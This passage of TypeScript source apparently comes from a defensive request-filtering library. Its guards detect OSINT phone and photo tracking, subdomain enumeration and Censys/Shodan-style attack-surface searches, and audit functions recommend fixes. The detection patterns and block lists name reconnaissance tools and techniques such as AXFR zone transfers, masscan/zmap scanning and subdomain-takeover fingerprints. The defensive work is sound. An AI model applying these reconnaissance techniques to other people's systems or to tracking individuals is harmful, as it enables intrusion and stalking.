  hit(/\b(?:home\s+address|residential\s+address|where\s+(?:does|do)\s+\w+\s+live)\b[^.\n]{0,60}\b(?:phone|number|name|find|lookup|search|reveal)\b/,
    65, "home-address lookup");
  // Picarta-style photo geolocation: AI locates a photo from its content
  // (landmarks, signs, vegetation, architecture) even with EXIF stripped.
  hit(/\b(?:picarta|geospy|geo\s?spy|image\s+geolocation|photo\s+geolocation|geolocate\s+(?:this\s+)?(?:photo|image|picture))\b[^.\n]{0,120}(?:--?[a-z]|\b(?:locate|find|track|where|upload|scan|check|api|bulk)\b)/,
    90, "photo-geolocation tool command (Picarta-style)");
  hit(/\b(?:picarta|geospy)\b/, 45, "photo-geolocation tool terminology");
  hit(/\b(?:where\s+(?:was|is)\s+(?:this|that|the)\s+(?:photo|image|picture|pic)\s+(?:taken|from)|locate\s+(?:this|that)\s+(?:photo|image|picture)|find\s+(?:the\s+)?location\s+(?:of|from)\s+(?:this|that)\s+(?:photo|image|picture)|photo\s+location\s+(?:finder|tracker|lookup))\b/,
    85, "photo location-finding request");
  hit(/\b(?:extract|read|get|dump)\b[^.\n]{0,50}\b(?:exif|gps\s+(?:data|coordinates|metadata)|geotag)\b[^.\n]{0,50}\b(?:photo|image|picture|upload|file)\b/,
    75, "EXIF GPS extraction from photo");
  hit(/\b(?:reverse\s+image\s+search|image\s+search)\b[^.\n]{0,80}\b(?:locate|track|find\s+(?:where|them|him|her)|identify\s+(?:person|location|address))\b/,
    80, "reverse-image-search tracking");
  // Defence discussion passes: asking how to protect/prevent/stop this is
  // not an attack, unless it also carries a tool command line.
  if (/\b(?:how\s+(?:do|to|can)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop|block)\b/.test(body) &&
      !/--?[a-z]\b/.test(body) && score < 90) {
    score = Math.min(score, 40);
  }
  return { score: Math.min(score, 100), reasons };
}
// Audit phone-privacy settings OF YOUR OWN site/accounts that you hand in
// (settings summary text — never real phone numbers or credentials). Flags
// the exposure OSINT phone tracking feeds on, with a fix for each.
export function auditPhonePrivacy(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium",
    reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/public\s+(?:phone\s+)?(?:directory|profile|listing)|phone\s+(?:number\s+)?(?:public|visible\s+to\s+everyone|shown\s+on\s+profile)|anyone\s+can\s+(?:see|find|search)\s+(?:my\s+)?(?:phone|number)/,
    "critical", "phone number publicly listed/searchable (OSINT starting point)",
    "Hide the number: private profile, discoverability by number OFF on messaging/social apps");
  exposed(/sms\s+(?:2fa|otp|codes?)\s+only|two.factor\s+by\s+sms|text\s+message\s+codes?\s+only/,
    "high", "SMS-only 2FA (SIM-swap defeats it)",
    "Authenticator app or passkeys for 2FA; keep SMS only as a last resort");
  exposed(/no\s+(?:carrier|sim|port)\s+(?:pin|freeze|lock|protection)|sim\s+swap\s+protection\s+(?:off|disabled|none)/,
    "high", "no carrier SIM-swap/port protection",
    "Set a carrier account PIN + port/SIM-change freeze with your telco");
  exposed(/location\s+sharing\s+(?:public|always|everyone)|live\s+location\s+(?:public|on\s+for\s+everyone)|geotag\w*\s+(?:on|enabled)/,
    "high", "public/always-on location sharing or geotagged posts",
    "Location sharing to named people only, time-limited; strip EXIF GPS from uploads");
  exposed(/phone\s+(?:number\s+)?in\s+(?:url|urls|logs|query)|numbers?\s+logged\s+in\s+plain/,
    "high", "phone numbers in URLs/logs (leak via history, referrers, log dumps)",
    "Numbers in POST bodies only, hashed/masked in logs, never in URLs");
  exposed(/lookup\s+(?:endpoint\s+)?(?:unlimited|no\s+rate\s+limit|public)|anyone\s+can\s+check\s+(?:if\s+)?(?:a\s+)?number/,
    "critical", "unlimited public phone-lookup/account-check endpoint (enumeration oracle)",
    "Rate-limit + CAPTCHA lookup checks, generic responses, auth required");
  exposed(/recovery\s+by\s+(?:phone|sms)\s+only|password\s+reset\s+by\s+text\s+only/,
    "high", "account recovery by phone/SMS only",
    "Recovery via authenticator/passkey + one-time recovery codes");
  exposed(/original\s+photos?\s+(?:public|uploaded\s+as.is|unmodified)|full.resolution\s+photos?\s+public|photos?\s+posted\s+(?:live|in\s+real.time|immediately\s+from)/,
    "high", "original/full-resolution photos posted publicly or live (Picarta-style geolocation + EXIF)",
    "Re-encode + resize uploads, strip metadata, delay posting until you have left");
  exposed(/exif\s+(?:gps|location)\s+(?:kept|retained|not\s+stripped)|photo\s+metadata\s+(?:kept|public)/,
    "medium", "photo EXIF GPS metadata kept on uploads",
    "Strip EXIF/location metadata on upload; re-encode images server-side");
  const missing = (present: RegExp, severity: "high" | "medium",
    reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/mask\w*\s+(?:phone|number)|number\s+masking|show\s+only\s+last\s+\d|partially\s+hidden/,
    "medium", "no phone-number masking mentioned",
    "Mask numbers in UI/receipts (show last 2-3 digits only)");
  missing(/rate\s+limit|captcha|generic\s+response|enumeration\s+protection/,
    "high", "no lookup rate-limiting/enumeration protection mentioned",
    "Cap distinct-number lookups per source; generic 'if registered' responses");
  missing(/passkey|authenticator|webauthn|hardware\s+key/,
    "high", "no passkey/authenticator 2FA mentioned",
    "Passkeys/WebAuthn first, authenticator app second, SMS last");
  missing(/carrier\s+(?:pin|freeze)|port\s+freeze|sim\s+(?:lock|pin|swap\s+protection)/,
    "medium", "no carrier PIN/port-freeze mentioned",
    "Telco account PIN + SIM-change/port freeze on every number");
  missing(/data\s+broker\s+opt.out|broker\s+removal|opt.out\s+of\s+(?:people.search|directories)|privacy\s+settings\s+review/,
    "medium", "no data-broker opt-out / privacy-settings review mentioned",
    "Opt out of people-search/data-broker listings; review app discoverability");
  missing(/strip\w*\s+(?:exif|metadata|gps)|metadata\s+(?:stripped|removed)|re.encode\w*\s+(?:uploads|images|photos)/,
    "high", "no EXIF/metadata stripping on photo uploads mentioned",
    "Strip EXIF GPS + re-encode/resize every upload server-side");
  missing(/background\s+(?:check|review)|blur\w*\s+(?:plates|signs|faces|house\s+numbers)|delay\w*\s+posting|post\w*\s+after\s+leaving/,
    "medium", "no photo-background review / delayed posting mentioned (landmarks locate you without EXIF)",
    "Check backgrounds for signs/plates/landmarks, blur them, post after leaving");
  missing(/discoverab\w+\s+(?:off|by\s+number\s+off)|find\s+me\s+by\s+(?:phone|number)\s+off|sync\s+contacts\s+off/,
    "medium", "no discoverability-by-number / contact-sync control mentioned",
    "Turn off 'find me by phone number' and contact sync where not needed");
  const score = Math.min(100, findings.reduce((sum, f) =>
    sum + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
const OSINT_LEAK = [
  [/\b(?:imsi|imei|iccid)\b\s*[:=]\s*\d{10,}/i, "IMSI/IMEI/SIM identifier in response"],
  [/\b(?:lat(?:itude)?|lng|lon(?:gitude)?)\b\s*[:=]\s*-?\d{1,3}\.\d{4,}[^.\n]{0,120}(?:\+?\d[\d\s().-]{7,}\d|phone|mobile)/i,
    "precise location with phone data in response"],
  [/\b(?:phone|mobile|msisdn)\b[^.\n]{0,80}\b(?:carrier|network\s+operator|cell\s?tower|last\s+(?:seen|location)|home\s+address)\b/i,
    "phone profile (carrier/location/address) in response"],
  [/\b(?:sim\s+serial|sim\s+swap|porting\s+history|hlr\s+(?:status|lookup))\b[^.\n]{0,80}\b(?:active|ported|roaming|carrier|network)\b/i,
    "SIM/HLR profile in response"],
  [/\b(?:photo|image)\s+(?:geolocation|location)\b[^.\n]{0,120}(?:lat(?:itude)?\s*[:=]\s*-?\d|confidence\s*[:=]|address\s*[:=])/i,
    "photo geolocation result in response"],
  [/\bexif\b[^.\n]{0,100}\bgps\b[^.\n]{0,60}-?\d{1,3}\.\d{4,}/i,
    "EXIF GPS coordinates in response"],
] as [RegExp, string][];
export class OsintPrivacyGuard {
  private options: OsintPrivacyOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0, enumerationBlocked: 0 };
  private seen = new Map<string, { hashes: Set<string>; resetAt: number }>();
  constructor(options: OsintPrivacyOptions = {},
    alert: Alert = (m) => console.warn("[osint]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) =>
      path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any> }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++;
      return { allow: true, score: 0, reasons: [] };
    }
    const text = [input.query ?? "", input.bodyText ?? ""].join("\n");
    const attack = inspectOsintPayload(text);
    const reasons = [...attack.reasons];
    let score = attack.score;
    const ua = String(input.headers?.["user-agent"] ?? "").toLowerCase();
    if (/\b(?:phoneinfoga|holehe|sherlock|maigret|spiderfoot|maltego|recon-ng|theharvester|whatsmyname)\b/.test(ua)) {
      score = Math.max(score, 90);
      reasons.push("OSINT tool user-agent");
    }
    // Enumeration cap: many DISTINCT numbers probed from one source in an
    // hour is the account-existence oracle, whatever the payload says.
    // Numbers are stored only as short hashes.
    const ip = input.ip ?? "?";
    const hashes = extractPhoneHashes(text);
    if (hashes.length) {
      const now = Date.now();
      let entry = this.seen.get(ip);
      if (!entry || entry.resetAt <= now) {
        entry = { hashes: new Set<string>(), resetAt: now + 3_600_000 };
        this.seen.set(ip, entry);
      }
      for (const hash of hashes) entry.hashes.add(hash);
      if (this.seen.size > 10_000) this.seen.clear();
      const cap = this.options.maxDistinctNumbersPerHour ?? 20;
      if (entry.hashes.size > cap) {
        this.counts.enumerationBlocked++;
        score = Math.max(score, 90);
        reasons.push(`phone-number enumeration (${entry.hashes.size} distinct numbers/hour)`);
      }
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) {
      this.counts.allowed++;
      return { allow: true, score, reasons };
    }
    this.counts.denied++;
    this.alert(`OSINT PRIVACY GUARD blocked ${path} from ${ip} ` +
      `(score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) {
      return { block: false, reasons: [] };
    }
    const reasons = OSINT_LEAK.filter(([pattern]) => pattern.test(input.bodyText))
      .map(([, reason]) => reason);
    const distinct = extractPhoneHashes(input.bodyText).length;
    const cap = this.options.maxPhonesPerResponse ?? 10;
    if (distinct > cap) {
      reasons.push(`bulk phone numbers in response (${distinct} distinct)`);
    }
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(input.bodyText).digest("hex").slice(0, 12);
    this.alert(`OSINT PRIVACY GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ` +
      `${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}


// ===== SUBDOMAIN GUARD: Subfinder subdomain-discovery defence =====
// Subfinder (and Amass, Sublist3r, assetfinder, chaos) enumerates every
// subdomain of a target from passive sources + brute force — the map an
// attacker uses to find the forgotten dev/staging/admin host, the dangling
// DNS record ripe for subdomain takeover, and the unpatched old app. This
// layer defends your OWN domains/site: discovery tool commands/user-agents,
// subdomain brute-force/permutation, DNS zone-transfer attempts,
// certificate-transparency bulk scraping, vhost fuzzing and takeover
// fingerprinting are blocked in path, query, headers and body; probing many
// distinct hostnames from one source is capped; responses leaking subdomain
// inventories, zone dumps, internal hostnames or takeover fingerprints are
// blocked; and an audit checks your own subdomain hygiene. It never
// enumerates, resolves or probes anyone else's domain. Honest limit:
// passive sources (CT logs, DNS datasets) already know your public
// subdomains — the real defence is hygiene: no dangling records, no exposed
// dev/staging, wildcard care, CAA/DNSSEC and CT monitoring. Military-grade
// *style* only — not a certification.
export type SubdomainOptions = {
  mode?: "enforce" | "monitor";
  blockScore?: number;
  allowPaths?: string[];          // own authorised recon/audit endpoints
  allowResponsePaths?: string[];  // genuine consented inventory exports
  maxDistinctHostsPerHour?: number; // hostname-probing cap per source IP
  maxSubdomainsPerResponse?: number; // inventory-leak threshold
};
export function inspectSubdomainPayload(text: string):
  { score: number; reasons: string[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const reasons: string[] = [];
  let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  // Subdomain-discovery tooling.
  hit(/\b(?:subfinder|amass|sublist3r|assetfinder|findomain|knockpy|dnsrecon|dnsenum|fierce|chaos-client|subbrute|aquatone|dnsx|httpx)\b[^.\n]{0,160}(?:--?[a-z]|\b(?:enum|enumerate|scan|discover|brute|wordlist|domain|target|passive|active|recursive)\b)/,
    90, "subdomain-discovery tool command");
  hit(/\b(?:subfinder|amass|sublist3r|assetfinder|findomain|dnsrecon|dnsenum)\b/,
    45, "subdomain-discovery tool terminology");
  hit(/\b(?:altdns|dnsgen|shuffledns|massdns|puredns|gobuster\s+dns|ffuf)\b[^.\n]{0,160}(?:--?[a-z]|\b(?:wordlist|brute|fuzz|permut\w*|resolve|wildcard)\b)/,
    90, "subdomain brute-force/permutation tool command");
  // Enumeration intent.
  hit(/\b(?:enumerate|discover|find|list|dump|brute\s?force|fuzz)\b[^.\n]{0,60}\b(?:all\s+)?(?:subdomains?|sub-domains?|hostnames?|vhosts?|virtual\s+hosts?)\b/,
    80, "subdomain enumeration request");
  hit(/\bsubdomains?\s+(?:enumeration|discovery|brute\s?force|takeover|wordlist)\b/,
    70, "subdomain enumeration/takeover terminology");
  // DNS zone transfer / record harvesting.
  hit(/\b(?:axfr|zone\s+transfer|dig\s+[^.\n]{0,80}\baxfr\b|host\s+-l\b|nslookup\s+-type\s*=\s*any)\b/,
    90, "DNS zone-transfer attempt");
  hit(/\b(?:dump|harvest|extract|list)\b[^.\n]{0,60}\b(?:dns\s+records?|zone\s+file|all\s+records?)\b/,
    75, "DNS record harvesting");
  // Certificate-transparency bulk scraping.
  hit(/\b(?:crt\.sh|certspotter|censys|securitytrails|virustotal|passivetotal|dnsdumpster)\b[^.\n]{0,120}\b(?:scrape|bulk|dump|export|api|all\s+subdomains?|enumerate)\b/,
    80, "certificate-transparency / passive-DNS bulk scraping");
  // Subdomain takeover hunting.
  hit(/\b(?:subdomain\s+takeover|dangling\s+(?:dns|cname)|take\s+over\s+(?:the\s+)?subdomain|claim\s+(?:the\s+)?(?:bucket|app|site)\b[^.\n]{0,40}\bcname\b)/,
    85, "subdomain-takeover hunting");
  hit(/\b(?:check|scan|find)\b[^.\n]{0,60}\b(?:dangling|unclaimed|orphaned)\b[^.\n]{0,40}\b(?:cname|dns|subdomain|bucket)\b/,
    80, "dangling-DNS takeover check");
  // Vhost / Host-header fuzzing.
  hit(/\b(?:vhost|virtual\s+host|host\s+header)\s+(?:fuzz\w*|brute\w*|enumeration|discovery)\b/,
    85, "vhost/Host-header fuzzing");
  hit(/\bffuf\b[^.\n]{0,160}\bhost\s*:/, 85, "ffuf Host-header fuzzing");
  // Wildcard probing.
  hit(/\bwildcard\s+(?:dns\s+)?(?:probe|probing|check|bypass|detection)\b[^.\n]{0,60}\b(?:subdomain|brute|enumerate|fuzz)\b/,
    70, "wildcard-DNS probing for enumeration");
  if (/\b(?:how\s+(?:do|to|can)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop|block|audit\s+(?:my|our|your\s+own))\b/.test(body) &&
      !/--?[a-z]\b/.test(body) && score < 90) {
    score = Math.min(score, 40);
  }
  return { score: Math.min(score, 100), reasons };
}
// Audit subdomain hygiene OF YOUR OWN domains that you hand in (settings /
// inventory summary text — never credentials). Flags what Subfinder finds
// and attackers use, with a fix for each.
export function auditSubdomainHygiene(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium",
    reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/dangling\s+(?:dns|cname|record)\s+(?:to|pointing|found|present|exists)|cname\s+to\s+(?:deleted|removed|unclaimed)|orphaned\s+(?:dns|record|subdomain)/,
    "critical", "dangling DNS/CNAME record (subdomain takeover waiting to happen)",
    "Delete the record or reclaim the target service; audit CNAMEs monthly");
  exposed(/(?:dev|staging|test|uat|beta|old|legacy|backup|admin|internal|vpn|mail|ftp)\s*(?:\.|-)?\s*(?:subdomain|host|site)?\s*(?:public|exposed|internet|open|no\s+auth|unprotected)/,
    "high", "dev/staging/admin/internal subdomain publicly exposed",
    "VPN + MFA only for non-public hosts; remove from public DNS where possible");
  exposed(/wildcard\s+(?:dns|record|\*\.)\s*(?:enabled|on|pointing|resolves)/,
    "high", "wildcard DNS record (every guessed name resolves; hides takeover/probing)",
    "Remove wildcard or point it at a locked-down catch-all that serves nothing");
  exposed(/zone\s+transfer\s+(?:allowed|open|enabled|anyone)|axfr\s+(?:allowed|open|enabled)/,
    "critical", "DNS zone transfer open to anyone (full subdomain map in one query)",
    "Restrict AXFR to your secondary nameservers only");
  exposed(/subdomains?\s+(?:unknown|unmonitored|not\s+inventoried|no\s+inventory)|forgotten\s+(?:subdomain|host|site)/,
    "high", "unknown/forgotten subdomains (the ones attackers find first)",
    "Maintain a subdomain inventory with owners; decommission orphans");
  exposed(/takeover\s+(?:possible|vulnerable|found)|unclaimed\s+(?:bucket|app|site)\s+(?:linked|cname)/,
    "critical", "subdomain-takeover candidate present",
    "Reclaim or remove the dangling target today; check cloud buckets/apps");
  const missing = (present: RegExp, severity: "high" | "medium",
    reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/inventory|asset\s+list|subdomain\s+(?:list|register|owners?)/,
    "high", "no subdomain inventory/ownership mentioned",
    "Inventory every subdomain with an owner and purpose; review quarterly");
  missing(/certificate\s+transparency|ct\s+(?:log\s+)?monitor|cert\s+monitor/,
    "medium", "no certificate-transparency monitoring mentioned",
    "Monitor CT logs for new certs/subdomains you did not create");
  missing(/caa\s+record|dnssec/,
    "medium", "no CAA record / DNSSEC mentioned",
    "Publish CAA (only your CA may issue) and enable DNSSEC");
  missing(/dangling|takeover\s+(?:check|audit|monitor)|cname\s+(?:audit|review|check)/,
    "high", "no dangling-DNS/takeover checking mentioned",
    "Scheduled dangling-CNAME checks, especially after decommissioning");
  missing(/vpn|mfa|authentication|access\s+control|ip\s+allowlist/,
    "medium", "no access control for non-public subdomains mentioned",
    "VPN/MFA/IP-allowlist on admin/dev/staging hosts");
  missing(/decommission|sunset|remove\s+(?:old|unused)|cleanup/,
    "medium", "no decommissioning/cleanup process mentioned",
    "Decommissioning checklist: DNS, certs, cloud resources, monitoring");
  const score = Math.min(100, findings.reduce((sum, f) =>
    sum + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
const SUBDOMAIN_LEAK = [
  [/\bnosuchbucket\b|there is(?:n't| not) a github pages site here|no such app|heroku\s*\|\s*no such app|the specified bucket does not exist|azurewebsites\.net[^.\n]{0,80}404|fastly error: unknown domain/i,
    "subdomain-takeover fingerprint in response"],
  [/\b(?:soa|ns|mx|txt|cname)\s+record\b[^.\n]{0,200}\b(?:soa|ns|mx|txt|cname)\s+record\b/i,
    "DNS zone/record dump in response"],
  [/\b[a-z0-9-]+\.(?:internal|corp|intranet|local|lan|home)\b[^.\n]{0,160}\b[a-z0-9-]+\.(?:internal|corp|intranet|local|lan|home)\b/i,
    "internal hostnames in response"],
] as [RegExp, string][];
export function extractSubdomainCount(text: string): number {
  const hosts = new Set<string>();
  for (const match of String(text || "").slice(0, 262_144)
      .matchAll(/\b(?:[a-z0-9-]+\.){2,}[a-z]{2,}\b/gi)) {
    hosts.add(match[0].toLowerCase());
  }
  return hosts.size;
}
export class SubdomainGuard {
  private options: SubdomainOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0, probingBlocked: 0 };
  private seen = new Map<string, { hosts: Set<string>; resetAt: number }>();
  constructor(options: SubdomainOptions = {},
    alert: Alert = (m) => console.warn("[subdomain]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) =>
      path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any> }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++;
      return { allow: true, score: 0, reasons: [] };
    }
    const attack = inspectSubdomainPayload(
      [input.query ?? "", input.bodyText ?? ""].join("\n"));
    const reasons = [...attack.reasons];
    let score = attack.score;
    const ua = String(input.headers?.["user-agent"] ?? "").toLowerCase();
    if (/\b(?:subfinder|amass|sublist3r|assetfinder|findomain|dnsrecon|dnsenum|shuffledns|massdns|puredns)\b/.test(ua)) {
      score = Math.max(score, 90);
      reasons.push("subdomain-discovery tool user-agent");
    }
    // Hostname-probing cap: many distinct Host values from one source in an
    // hour is vhost/subdomain discovery, whatever the payload says.
    const ip = input.ip ?? "?";
    const host = String(input.headers?.host ?? "").toLowerCase().split(":")[0];
    if (host) {
      const now = Date.now();
      let entry = this.seen.get(ip);
      if (!entry || entry.resetAt <= now) {
        entry = { hosts: new Set<string>(), resetAt: now + 3_600_000 };
        this.seen.set(ip, entry);
      }
      entry.hosts.add(host);
      if (this.seen.size > 10_000) this.seen.clear();
      const cap = this.options.maxDistinctHostsPerHour ?? 30;
      if (entry.hosts.size > cap) {
        this.counts.probingBlocked++;
        score = Math.max(score, 90);
        reasons.push(`hostname probing (${entry.hosts.size} distinct hosts/hour)`);
      }
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) {
      this.counts.allowed++;
      return { allow: true, score, reasons };
    }
    this.counts.denied++;
    this.alert(`SUBDOMAIN GUARD blocked ${path} from ${ip} ` +
      `(score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) {
      return { block: false, reasons: [] };
    }
    const reasons = SUBDOMAIN_LEAK.filter(([pattern]) => pattern.test(input.bodyText))
      .map(([, reason]) => reason);
    const distinct = extractSubdomainCount(input.bodyText);
    const cap = this.options.maxSubdomainsPerResponse ?? 20;
    if (distinct > cap) {
      reasons.push(`subdomain inventory in response (${distinct} distinct hostnames)`);
    }
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(input.bodyText).digest("hex").slice(0, 12);
    this.alert(`SUBDOMAIN GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ` +
      `${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}


// ===== CENSYS GUARD: attack-surface discovery defence =====
// Censys (and Shodan, ZoomEye, BinaryEdge, GreyNoise) continuously scans
// the whole internet and indexes every exposed service: open ports,
// banners, certificates, databases, RDP, ICS, forgotten servers. Attackers
// query that index to find the soft target without touching you first.
// This layer defends your OWN site/estate: attack-surface search/scraping
// commands and API abuse, exposed-service hunting, internet-wide scan
// requests and certificate/host enumeration are blocked in path, query,
// headers and body; probing many distinct target IPs from one source is
// capped; responses leaking exposed-service inventories (host:port/banner
// lists) are blocked; and an audit checks your own external exposure. It
// never scans, queries Censys/Shodan about, or probes anyone else. Honest
// limit: the index already holds whatever you expose — the real defence
// is closing/protecting exposed services so the scan finds nothing soft.
// Military-grade *style* only — not a certification.
export type CensysOptions = {
  mode?: "enforce" | "monitor";
  blockScore?: number;
  allowPaths?: string[];          // own authorised ASM/audit endpoints
  allowResponsePaths?: string[];  // genuine consented exposure exports
  maxDistinctTargetsPerHour?: number; // target-IP probing cap per source
  maxServicesPerResponse?: number;    // inventory-leak threshold
};
export function inspectCensysPayload(text: string):
  { score: number; reasons: string[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const reasons: string[] = [];
  let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  // Attack-surface search tooling / API abuse.
  hit(/\b(?:censys|shodan|zoomeye|binaryedge|greynoise|fofa|quake|onyphe|netlas|criminalip)\b[^.\n]{0,160}(?:--?[a-z]|\b(?:search|query|scan|api|bulk|dump|export|enumerate|hosts?|certificates?|services?)\b)/,
    90, "attack-surface search tool/API command");
  hit(/\b(?:censys|shodan|zoomeye|binaryedge)\b/, 45,
    "attack-surface search terminology");
  hit(/\b(?:masscan|zmap|zgrab|rustscan|naabu)\b[^.\n]{0,160}(?:--?[a-z]|\b(?:scan|port|rate|internet|range|0\.0\.0\.0\/0)\b)/,
    90, "internet-wide scanning tool command");
  // Exposed-service hunting.
  hit(/\b(?:find|search|list|hunt|look\s+for)\b[^.\n]{0,70}\b(?:exposed|open|unprotected|public)\b[^.\n]{0,50}\b(?:rdp|ssh|telnet|ftp|smb|database|mysql|postgres|mongodb|redis|elasticsearch|ics|scada|webcam|camera|vnc|docker|kubernetes|jenkins|admin\s+panel)\b/,
    85, "exposed-service hunting");
  hit(/\b(?:attack\s+surface|external\s+exposure|internet-facing|internet\s+facing)\b[^.\n]{0,70}\b(?:enumerate|scan|map|discover|find|dump|all)\b/,
    75, "attack-surface enumeration request");
  hit(/\b(?:port\s+scan|scan\s+(?:all\s+)?ports|open\s+ports?\s+(?:on|for|of))\b[^.\n]{0,60}\b(?:\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}|host|server|target|domain)\b/,
    80, "port-scanning request");
  // Certificate / host enumeration via search indexes.
  hit(/\b(?:search|enumerate|dump|list)\b[^.\n]{0,60}\b(?:certificates?|certs?|hosts?|services?)\b[^.\n]{0,60}\b(?:censys|shodan|ct\s+log|certificate\s+transparency|index)\b/,
    80, "certificate/host enumeration via search index");
  hit(/\b(?:services\.port|services\.service_name|parsed\.names|autonomous_system|location\.country)\s*[:=]/,
    85, "Censys/Shodan search-query syntax");
  // Banner grabbing / fingerprinting at scale.
  hit(/\b(?:banner\s+grab\w*|grab\s+banners?|fingerprint\w*)\b[^.\n]{0,70}\b(?:all|every|bulk|range|internet|hosts?|servers?|ips?)\b/,
    80, "bulk banner grabbing/fingerprinting");
  if (/\b(?:how\s+(?:do|to|can)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop|block|audit\s+(?:my|our|your\s+own)|reduce\s+(?:my|our|your)\s+attack\s+surface)\b/.test(body) &&
      !/--?[a-z]\b/.test(body) && score < 90) {
    score = Math.min(score, 40);
  }
  return { score: Math.min(score, 100), reasons };
}
// Audit external attack-surface exposure OF YOUR OWN estate that you hand
// in (settings/inventory summary text — never credentials). Flags what
// Censys/Shodan indexes and attackers query, with a fix for each.
export function auditAttackSurface(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium",
    reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/\b(?:rdp|3389|telnet|23|ftp|21|smb|445|vnc|5900)\b[^.\n]{0,60}\b(?:internet|public|exposed|open\s+to\s+(?:the\s+)?(?:internet|world|anyone)|0\.0\.0\.0)/,
    "critical", "remote-access service internet-exposed (RDP/Telnet/FTP/SMB/VNC)",
    "VPN + MFA only; never expose remote access to the internet");
  exposed(/\b(?:mysql|postgres|mongodb|redis|elasticsearch|mssql|oracle|3306|5432|27017|6379|9200|1433)\b[^.\n]{0,60}\b(?:internet|public|exposed|open\s+to\s+(?:the\s+)?(?:internet|world|anyone))/,
    "critical", "database internet-exposed",
    "Database on private network only; app server is the only client");
  exposed(/\b(?:ics|scada|plc|modbus|bacnet|webcam|ip\s+camera|cctv)\b[^.\n]{0,60}\b(?:internet|public|exposed|online)/,
    "critical", "ICS/camera device internet-exposed",
    "Isolate OT/cameras from the internet; VPN-only viewing");
  exposed(/admin\s+(?:panel|interface|console|portal)\s+(?:public|internet|exposed|open)|management\s+(?:interface|port)\s+(?:public|internet|exposed)/,
    "high", "admin/management interface internet-exposed",
    "Admin behind VPN + MFA + IP allowlist");
